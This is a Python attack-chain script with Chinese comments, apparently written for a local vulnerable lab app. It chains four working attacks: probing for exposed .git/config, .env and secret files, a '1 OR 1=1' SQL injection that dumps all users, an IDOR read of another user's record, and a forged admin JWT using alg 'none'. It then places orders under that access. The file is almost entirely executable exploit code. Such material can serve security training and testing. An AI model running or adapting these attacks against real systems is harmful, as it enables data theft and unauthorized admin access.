"""组合攻击链：4 个独立单点，串成一条链。

链：侦察（信息泄露）→ 打点（SQLi 拿凭证）→ 越权（IDOR 拿数据）→ 提权（JWT 伪造）

每个环节单独可验，串起来才是"攻破"。
"""

from __future__ import annotations

import base64
import json
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
BASE = "http://127.0.0.1:8765"


def get(path, timeout=5):
    try:
        with urllib.request.urlopen(BASE + path, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:60]


def post(path, body="", headers=None, timeout=5):
    req = urllib.request.Request(BASE + path, data=body.encode(),
                                 headers=headers or {"Content-Type": "application/json"},
                                 method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:60]


def b64(o):
    return base64.urlsafe_b64encode(json.dumps(o, separators=(",", ":")).encode()).rstrip(b"=").decode()


STEPS = []


def record(step, ok, evidence):
    STEPS.append({"step": step, "ok": ok, "evidence": evidence})
    print(f"  {'✓' if ok else '✗'} {step}")
    if evidence:
        print(f"      {evidence}")
    return ok


def main():
    print("=" * 62)
    print("组合攻击链：侦察 → 打点 → 越权 → 提权")
    print("=" * 62)

    # ① 侦察：找暴露的元数据
    intel = {}
    for p in ("/static/.git/config", "/static/.env", "/static/_secret/flag.txt"):
        c, b = get(p)
        if c == 200:
            intel[p] = b.strip()[:40]
    record("① 侦察：发现暴露文件", len(intel) > 0, json.dumps(intel, ensure_ascii=False)[:100])

    # ② 打点：SQL 注入拿所有用户
    c, b = get("/sqli?q=" + urllib.parse.quote("1 OR 1=1"))
    leaked = []
    if c == 200:
        try:
            leaked = json.loads(b)
        except Exception:
            pass
    record("② 打点：SQLi 泄露全表", len(leaked) >= 3,
           f"拿到 {len(leaked)} 条: {leaked[:2]}")

    # ③ 越权：用查到的 id 直接读别人
    target_id = leaked[1][0] if len(leaked) > 1 else 2
    c, b = get(f"/user/{target_id}")
    record(f"③ 越权：IDOR 读 user/{target_id}", c == 200 and "data" in b, b[:60])

    # ④ 提权：伪造 admin JWT
    tok = b64({"alg": "none", "typ": "JWT"}) + "." + b64({"uid": 1, "role": "admin"}) + "."
    c, b = post("/auth", "", {"Authorization": f"Bearer {tok}"})
    record("④ 提权：伪造 admin token", c == 200 and "true" in b, b[:60])

    # ⑤ 用 admin 权限做最后一件事：买断库存
    ok_cnt = 0
    for _ in range(3):
        c, b = post("/buy", json.dumps({"item": 1, "qty": 2}))
        if c == 200:
            ok_cnt += 1
    record("⑤ 收口：以 admin 身份下单", ok_cnt > 0, f"{ok_cnt}/3 成功")

    print("=" * 62)
    ok = sum(1 for s in STEPS if s["ok"])
    print(f"链条完成度: {ok}/{len(STEPS)}  {'攻破' if ok == len(STEPS) else '部分'}")
    Path("chain_result.json").write_text(json.dumps(STEPS, ensure_ascii=False, indent=1),
                                         encoding="utf-8")
    return 0 if ok == len(STEPS) else 1


if __name__ == "__main__":
    sys.exit(main())
